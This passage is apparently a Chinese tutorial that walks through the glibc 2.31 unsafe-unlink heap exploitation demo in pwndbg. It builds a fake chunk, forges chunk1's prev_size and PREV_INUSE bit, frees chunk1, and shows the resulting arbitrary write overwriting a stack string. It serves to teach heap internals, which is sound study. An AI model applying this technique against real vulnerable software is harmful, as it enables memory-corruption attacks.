![图片描述](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/d59ef212bf5284a9.webp)  
第二个网址：unlink_chunk 函数源码  

![图片描述](https://cdn.jsdelivr.net/gh/zhiyu-zeng/img@main/img/2026/12/7db986ae0b6c2813.webp)

## 调试

* * *

### 开始

我们直接在 `chunk0` 和 `chunk1` 创建后下断点

```bash
pwndbg> #22| chunk0_ptr = (uint64_t*) malloc(malloc_size); //chunk0
pwndbg> #23| uint64_t *chunk1_ptr  = (uint64_t*) malloc(malloc_size); //chunk1

pwndbg> # 直接断点在 chunk 创建后
pwndbg> b 24
Breakpoint 1 at 0x1223: file glibc_2.31/unsafe_unlink.c, line 24.
pwndbg> run

pwndbg> # 查看 chunk0_ptr 和 chunk1_ptr 的值
pwndbg> # 其内保存的是 malloc 返回的 mem 指针，mem 是指向用户实际可用内存空间的指针
pwndbg> p chunk0_ptr
$1 = (uint64_t *) 0x5555555592a0
pwndbg> p chunk1_ptr 
$2 = (uint64_t *) 0x5555555596d0

pwndbg> heap
Allocated chunk | PREV_INUSE
Addr: 0x555555559000
Size: 0x290 (with flag bits: 0x291)

Allocated chunk | PREV_INUSE        <- chunk0_ptr
Addr: 0x555555559290                <- 0x5555555592a0(mem) - 0x10
Size: 0x430 (with flag bits: 0x431)

Allocated chunk | PREV_INUSE        <- chunk1_ptr
Addr: 0x5555555596c0                <- 0x5555555596d0(mem) - 0x10
Size: 0x430 (with flag bits: 0x431)

Top chunk | PREV_INUSE
Addr: 0x555555559af0
Size: 0x20510 (with flag bits: 0x20511)
```

### chunk0 中 fake chunk 的构建

```bash
pwndbg> # 29|  chunk0_ptr[1] = chunk0_ptr[-1] - 0x10;
pwndbg> b 29
Breakpoint 2 at 0x555555555281: file glibc_2.31/unsafe_unlink.c, line 29.
pwndbg> c
pwndbg> p chunk0_ptr
$1 = (uint64_t *) 0x5555555592a0

pwndbg> # 原始的 chunk0
pwndbg> x/6gx 0x5555555592a0-0x10
0x555555559290: 0x0000000000000000      0x0000000000000431
0x5555555592a0: 0x0000000000000000      0x0000000000000000
0x5555555592b0: 0x0000000000000000      0x0000000000000000

pwndbg> # 构造 fake chunk 的 size （chunk0_ptr[1]）
pwndbg> # 运行 29|  chunk0_ptr[1] = chunk0_ptr[-1] - 0x10;
pwndbg> n
pwndbg> x/6gx 0x5555555592a0-0x10
0x555555559290: 0x0000000000000000    0x0000000000000431 <-chunk0_ptr[-2]&[-1]
0x5555555592a0: 0x0000000000000000    0x0000000000000421 <-chunk0_ptr[0] & [1]
0x5555555592b0: 0x0000000000000000    0x0000000000000000 <-chunk0_ptr[2] & [3]

pwndbg> # 构造 fake chunk 的 fd （chunk0_ptr[2]）
pwndbg> # 运行 31| chunk0_ptr[2] = (uint64_t) &chunk0_ptr-(sizeof(uint64_t)*3);
pwndbg> n
pwndbg> n
pwndbg> x/8gx 0x5555555592a0-0x10
0x555555559290: 0x0000000000000000    0x0000000000000431 <-chunk0_ptr[-2]&[-1]
0x5555555592a0: 0x0000000000000000    0x0000000000000421 <-chunk0_ptr[0] & [1]
0x5555555592b0: 0x0000555555558038    0x0000000000000000 <-chunk0_ptr[2] & [3]
0x5555555592c0: 0x0000000000000000    0x0000000000000000 <-chunk0_ptr[3] & [4]

pwndbg> # 构造 fake chunk 的 bk （chunk0_ptr[3]）
pwndbg> # 运行 34| chunk0_ptr[3] = (uint64_t) &chunk0_ptr-(sizeof(uint64_t)*2);
pwndbg> n
pwndbg> n
pwndbg> n
pwndbg> x/8gx 0x5555555592a0-0x10
0x555555559290: 0x0000000000000000   0x0000000000000431  <-chunk0_ptr[-2]&[-1]
0x5555555592a0: 0x0000000000000000   0x0000000000000421  <-chunk0_ptr[0] & [1]
0x5555555592b0: 0x0000555555558038   0x0000555555558040  <-chunk0_ptr[2] & [3]
0x5555555592c0: 0x0000000000000000   0x0000000000000000  <-chunk0_ptr[3] & [4]

pwndbg> # 于是我们在 chunk0 中我们可控制的区域构建了一个假的 chunk： fake chunk  \
下面的 p = chunk0_ptr  \
  prev_size: 0x0000000000000000                     \
size(A|M|P): 0x0000000000000421  ((p->size) - 0x10) \
         fd: 0x0000555555558038  (&p-24)            \
         bk: 0x0000555555558040  (&p-16)            \
```

### 修改 chunk1，使其被free时触发向后合并，unlink fake chunk

```bash
pwndbg> # 39|  uint64_t *chunk1_hdr = chunk1_ptr - header_size;
pwndbg> # 42|  chunk1_hdr[0] = malloc_size;
pwndbg> # 45|  chunk1_hdr[1] &= ~1;

pwndbg> # 原始 chunk1
pwndbg> # 运行 39|  uint64_t *chunk1_hdr = chunk1_ptr - header_size;
pwndbg> # 这里定义了 chunk1_hdr 指向 chunk1 header
pwndbg> b 40
pwndbg> c
pwndbg> x/6gx chunk1_hdr 
0x5555555596c0: 0x0000000000000000      0x0000000000000431
0x5555555596d0: 0x0000000000000000      0x0000000000000000
0x5555555596e0: 0x0000000000000000      0x0000000000000000

pwndbg> # 将 chunk1 的 prev_size 修改为 0x420
pwndbg> # 
pwndbg> # 运行 42|  chunk1_hdr[0] = malloc_size;
pwndbg> #
pwndbg> # 前面定义了 chunk1_hdr 指向 chunk1 header，则 chunk1_hdr[0] 
pwndbg> # 指向 chunk1 prev_size
pwndbg> n
pwndbg> n
pwndbg> n
pwndbg> x/6gx chunk1_hdr 
0x5555555596c0: 0x0000000000000420      0x0000000000000431
0x5555555596d0: 0x0000000000000000      0x0000000000000000
0x5555555596e0: 0x0000000000000000      0x0000000000000000
pwndbg> # 上一个 chunk 的大小 prev_size 被修改为 0x420，与 fake chunk 的大小一致
pwndbg> # 这会导致使用 p - prev_size 访问操作上一个 chunk 时操作的是我们精心构造的
pwndbg> # fake chunk 而非 chunk0

pwndbg> # 将 chunk1 的标志位 P（PREV_INUSE）‌ 修改为 0，导致向后合并
pwndbg> # 运行 45|  chunk1_hdr[1] &= ~1;
pwndbg> # 前面定义了 chunk1_hdr 指向 chunk1 header，则 chunk1_hdr[0] 指向
pwndbg> # chunk1 size & AMP
pwndbg> # 这行代码可以做到这个的原因详见上面`详细注释`一栏中对此行代码的注释
pwndbg> n
pwndbg> n
pwndbg> n
pwndbg> x/6gx chunk1_hdr 
0x5555555596c0: 0x0000000000000420      0x0000000000000430
0x5555555596d0: 0x0000000000000000      0x0000000000000000
0x5555555596e0: 0x0000000000000000      0x0000000000000000
pwndbg> # size & AMP 从 0x431 变成了 0x430，标志位 P（PREV_INUSE）‌ 变成 0，
pwndbg> #     标志位 P（PREV_INUSE）：前一个 chunk 是否在使用，1 为使用中，0 空闲
pwndbg> # 导致 glibc 在 free chunk1 时，认为其上一个 chunk 已经被 free ，触发
pwndbg> # 向后合并，进而 unlink 前一个 chunk
```

### free chunk1

###### top chunk

###### 紧贴 top chunk 的 chunk 被 free 后会合并入 top chunk 而不进入 bins

###### pwndbg 指令中 heap 和 top chunk 的区别，以及在利用时它们输出可能存在矛盾的原因

```pwndbg
pwndbg> # 看一下此时的堆
pwndbg> heap
Allocated chunk | PREV_INUSE
Addr: 0x555555559000
Size: 0x290 (with flag bits: 0x291)

Allocated chunk | PREV_INUSE
Addr: 0x555555559290
Size: 0x430 (with flag bits: 0x431)

Allocated chunk
Addr: 0x5555555596c0
Size: 0x430 (with flag bits: 0x430)

Top chunk | PREV_INUSE
Addr: 0x555555559af0
Size: 0x20510 (with flag bits: 0x20511)

pwndbg> # 当前的 bins 都是空的，我改了一下排版让输出不会那么长
pwndbg> bins
tcachebins     empty
fastbins       empty
unsortedbin    empty
smallbins      empty
largebins      empty

pwndbg> # 打印堆顶 top chunk 信息
pwndbg> top-chunk 
Top chunk | PREV_INUSE
Addr: 0x555555559af0
Size: 0x20510 (with flag bits: 0x20511)




pwndbg> # 运行 49|  free(chunk1_ptr);
pwndbg> b 50
pwndbg> c

pwndbg> # 再次查看 heap，我们发现没有什么改变，只是 top chunk 变成了 Allocated chunk
pwndbg> heap
Allocated chunk | PREV_INUSE
Addr: 0x555555559000
Size: 0x290 (with flag bits: 0x291)

Allocated chunk | PREV_INUSE
Addr: 0x555555559290
Size: 0x430 (with flag bits: 0x431)

Allocated chunk
Addr: 0x5555555596c0
Size: 0x430 (with flag bits: 0x430)

Allocated chunk | PREV_INUSE
Addr: 0x555555559af0
Size: 0x20510 (with flag bits: 0x20511)

pwndbg> # bins 依然都是空的，free 的 chunk 没有进入任何 bin。
pwndbg> bins
tcachebins     empty
fastbins       empty
unsortedbin    empty
smallbins      empty
largebins      empty

pwndbg> # 我们发现 top chunk 实际上变大了
pwndbg> top-chunk 
Top chunk | PREV_INUSE
Addr: 0x5555555592a0
Size: 0x20d60 (with flag bits: 0x20d61)

pwndbg> # 让我们回忆一下 free 前的 top-chunk
pwndbg> # Top chunk | PREV_INUSE
pwndbg> # Addr: 0x555555559af0
pwndbg> # Size: 0x20510 (with flag bits: 0x20511)
pwndbg> # 我们发现堆顶空闲区 top chunk 在 free 后变大了（size 0x20510 -> 0x20d60）
pwndbg> # ‌
pwndbg> # ‌top chunk 是堆顶的一块特殊空闲内存，位于堆的地址最高处，当所有空闲链表（bin）
pwndbg> # ‌都找不到合适的内存块时，malloc 会直接从 top chunk 上切一块下来分给用户，
pwndbg> # ‌top chunk 指针上移。
pwndbg> # ‌另，如果 free 的内存块如果恰好紧邻 top chunk 下方，就会和 top chunk 合并
pwndbg> # ‌
pwndbg> # ‌这里 free 的 chunk 紧贴着 top chunk，所以被合并到了 top chunk 中，
pwndbg> # ‌top chunk 增大，top chunk 指针下移回落。所以我们使用 bins 时发现 chunk
pwndbg> # ‌没有进入任何 bin，bins 中依然是空的，chunk 被合并入了 top chunk 。
pwndbg> # ‌
pwndbg> # ‌观察 free 前后指令 top-chunk 的回显，发现 top chunk 从 0x555555559af0
pwndbg> # ‌下移到了 0x5555555592a0，其 size 从 0x20510 增大到了 0x20d60
pwndbg> # ‌    python -c "print(hex(0x20d60 - 0x20510))"
pwndbg> # ‌发现 top chunk 的大小变化为 0x20d60 - 0x20510 = 0x850
pwndbg> # ‌而 0x850 = 0x430 + 0x420，正好是我们 free 的 chunk1(size 0x430) 和
pwndbg> # ‌被向后合并的 fake chunk (size 0x420) 加起来的大小，增加的部分就是被 free
pwndbg> # ‌的 chunk1 和 fake chunk
pwndbg> # ‌
pwndbg> # ‌
pwndbg> # ‌ 
pwndbg> # ‌而在我们调试时发现，heap 显示的堆空间中 top chunk 变成了 `Allocated
pwndbg> # ‌chunk`，且 top chunk 的大小没有改变，与指令 top-chunk 的回显矛盾。
pwndbg> # 
pwndbg> # ‌这是因为两个命令读取的东西是不同的
pwndbg> # 
pwndbg> # heap 是由 pwndbg 自己线性遍历，从堆基址开始，读每一个 chunk 的 size 字段来
pwndbg> # 定位下一个 chunk 。在这里，我们在 chunk0 的 user data 段中构建 fake chunk，
pwndbg> # fake chunk 随 chunk1 一起合并到 top chunk 后，chunk0 header 遗留在哪里，
pwndbg> # 不属于任何 chunk。（被合并的是 fake chunk，从 chunk0 用户数据段开始）
pwndbg> # 
pwndbg> # ‌于是 heap 从堆基址开始，通过 glibc 创建的第一个 chunk（程序使用了 tcache，
pwndbg> # ‌这是 glibc 在堆开头自动分配的 tcache 管理结构，而不是我们 malloc 出来的）
pwndbg> # ‌的 size 计算到这个遗留的 chunk0 header，进而通过 chunk0 header 遗留的
pwndbg> # size（我们构建 fake chunk 时没有伤害 chunk0 header 中的数据，其值 0x431
pwndbg> # 没有改变）计算到已经在 top chunk 中成为垃圾值的 chunk1 header，继续通过
pwndbg> # chunk1 header 遗留的 size 字段计算得到 top chunk 合并后残留的旧
pwndbg> # top chunk header，而 top chunk 只会在新的 top chunk 头更新 size 值，
pwndbg> # heap 命令得到的是残留数据中的旧数据
pwndbg> # ‌
pwndbg> # ‌而 top-chunk 读取的是 glibc 的 main_arena.top 指针，是 glibc 维护的真实
pwndbg> # ‌值。于是被残留数据欺骗的指令 heap 其回显与指令 top-chunk 矛盾
pwndbg> # ‌
pwndbg> # ‌其他细节（如 unlink）详见对源码的`详细注释`
```

### 篡改字符串

请结合前面的源码 [#详细注释](#%E8%AF%A6%E7%BB%86%E6%B3%A8%E9%87%8A) 观看

```pwndbg
pwndbg> # ‌52 |    char victim_string[8];
pwndbg> # ‌53 |    strcpy(victim_string,"Hello!~");
pwndbg> # ‌54 |    chunk0_ptr[3] = (uint64_t) victim_string;
pwndbg> # ‌58 |    chunk0_ptr[0] = 0x4141414142424242LL;

pwndbg> # ‌篡改字符串前
pwndbg> # ‌运行
pwndbg> # ‌52 |    char victim_string[8];
pwndbg> # ‌53 |    strcpy(victim_string,"Hello!~");
pwndbg> b 54
pwndbg> c
pwndbg> #
pwndbg> ‌
pwndbg> # 查看 victim_string 的地址
pwndbg> p &victim_string
$1 = (char (*)[8]) 0x7fffffffda00
pwndbg> # 查看 victim_string 的值
pwndbg> p victim_string
$2 = "Hello!~"
pwndbg> # 查看 victim_string 地址处的值
pwndbg> x/2gx 0x7fffffffda00
0x7fffffffda00: 0x007e216f6c6c6548      0x00005555555596c0
pwndbg> x/2gx &victim_string
0x7fffffffda00: 0x007e216f6c6c6548      0x00005555555596c0
pwndbg> # 这两行命令其实是一样的，因为我们 p &victim_string 已经得知
pwndbg> # &victim_string = 0x7fffffffda00，但我就是想写
pwndbg> # 通过 python repl 中 hex(ord('H'))、hex(ord('e'))、hex(ord('l'))
pwndbg> # 可以验证地址中的值没有问题。
pwndbg> 
pwndbg> 
pwndbg> # ‌查看 chunk0_ptr
pwndbg> p chunk0_ptr 
$3 = (uint64_t *) 0x555555558038
pwndbg> p &chunk0_ptr 
$4 = (uint64_t **) 0x555555558050 <chunk0_ptr>
pwndbg> # ‌我们发现
pwndbg> # ‌0x555555558050(chunk0_ptr) - 0x555555558038(chunk0_ptr) = 0x18
pwndbg> # ‌                                                        = 24 = 8*3
pwndbg> # ‌所以 chunk0_ptr = &chunk0_ptr - 24,  chunk0_ptr[3] = &chunk0_ptr
pwndbg> # ‌chunk0_ptr 指向其物理地址的 24 字节前，则 chunk0_ptr[3] 指向并可以修改 
pwndbg> # ‌chunk0_ptr 的值，与我们`详细注释`中在此行代码附近的注释相符


pwndbg> # ‌运行  54|  chunk0_ptr[3] = (uint64_t) victim_string;
pwndbg> n 
pwndbg> p chunk0_ptr 
$5 = (uint64_t *) 0x7fffffffda00
pwndbg> # ‌如我们所料，chunk0_ptr[3] 指向 chunk0_ptr 的物理地址 &chunk0_ptr，这行
pwndbg> # ‌代码将 chunk0_ptr 指针修改为 (uint64_t) victim_string，即 chunk0_ptr
pwndbg> # ‌指针保存的是 victim_string 的地址，指向 victim_string
pwndbg> # ‌
pwndbg> # ‌在上面的代码中，我们知道 &victim_string = 0x7fffffffda00，这里的
pwndbg> # ‌chunk0_ptr 保存的确实是 &victim_string


pwndbg> # ‌运行  58 |    chunk0_ptr[0] = 0x4141414142424242LL;
pwndbg> b 59
pwndbg> c
pwndbg> x/2gx victim_string
0x7fffffffda00: 0x4141414142424242      0x00005555555596c0
pwndbg> # ‌因为 chunk0_ptr 保存 &victim_string，则 chunk0_ptr[0] 指向
pwndbg> # ‌victim_string，chunk0_ptr[0] = 0x4141414142424242LL; 实际
pwndbg> # ‌修改了 victim_string 的值，变为 BBBBAAAA
pwndbg> # ‌
pwndbg> # ‌顺带补充一下`详细注释`中提到的： \
在我的 GNU/Linux 7.1.5+kali-amd64 (2026-07-29) x86_64 Kali GNU/Linux Rolling\
上，victim_string 附近的布局如上面所示\
pwndbg> x/2gx victim_string       \
0x7fffffffda00: 0x4141414142424242      0x00005555555596c0  \
每次运行时，上面的 `0x00005555555596c0` 处的值是随机的，不过末 1 字节（如 \
上面 `0x00005555555596c0` 中的 `c0` 处）总不是 \0，最后的 printf 输出时 \
总是带上随机字符，如 BBBBAAAA��▒��U                                   \
\
而在我的云服务器 GNU/Linux 5.15.0-191-generic x86_64 Ubuntu 22.04.5 LTS 上 \
pwndbg> x/4gx &victim_string      \
0x7fffffffe360: 0x007e216f6c6c6548      0x448aa771be2b2000  \
0x7fffffffe370: 0x0000000000000000      0x00007ffff7df9083  \
上面的 `0x448aa771be2b2000` 也是随机的，但末字节总为 `00`(\0)，使 \
得 "BBBBAAAA" 总是被正确截断，输出纯净的 "BBBBAAAA"
```

本文完 `៷>ᴗ<៷`
